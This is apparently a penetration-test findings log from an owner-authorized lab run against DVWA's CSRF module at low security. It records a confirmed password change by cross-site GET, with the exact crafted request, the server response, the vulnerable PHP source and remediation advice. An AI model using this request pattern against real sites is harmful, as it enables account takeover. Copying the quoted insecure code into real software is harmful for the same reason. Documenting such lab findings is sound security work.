# Findings Log — DVWA Cross Site Request Forgery (CSRF), Security: Low

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Cross Site Request Forgery (CSRF)
- Security level: low
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Password change is vulnerable to a bare cross-site GET request
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/csrf/
- Timestamp: 2026-08-18T11:10:11Z
- Description: LOW accepts a password change over GET with no CSRF token, no origin check, and no current-password requirement. Triggering the request while authenticated as `gordonb` changed the account password to `lowcsrf18`, and the new password successfully authenticated.
- Evidence:
  - Command: gordonb authenticated through Kali curl via Burp, security set to low, then GET `/dvwa/vulnerabilities/csrf/?password_new=lowcsrf18&password_conf=lowcsrf18&Change=Change&proof=csrflow20260818`; verify by logging in as `gordonb/lowcsrf18`
  - Output: response body contained `Password Changed.` and re-login with the new password succeeded.
  - Request/Response:

```http
GET /dvwa/vulnerabilities/csrf/?password_new=lowcsrf18&password_conf=lowcsrf18&Change=Change&proof=csrflow20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=bj074d035hkedrh0hvc1ogd2kf; security=low
Connection: keep-alive
```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Password Changed.</pre>
```
- Impact: Any attacker who can cause a victim browser to request the crafted URL can change that victim's password without consent.
- Remediation: Require a strong per-request CSRF token, use POST for state-changing actions, and require re-authentication/current-password confirmation for sensitive account changes.
- Vulnerable code:

```php
if( isset( $_GET[ 'Change' ] ) ) {
	$pass_new  = $_GET[ 'password_new' ];
	$pass_conf = $_GET[ 'password_conf' ];
	...
	$insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" . $current_user . "';";
}
```
- Why it is vulnerable: A sensitive state change is bound directly to attacker-controllable GET parameters with no anti-CSRF control.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\source\low.php`
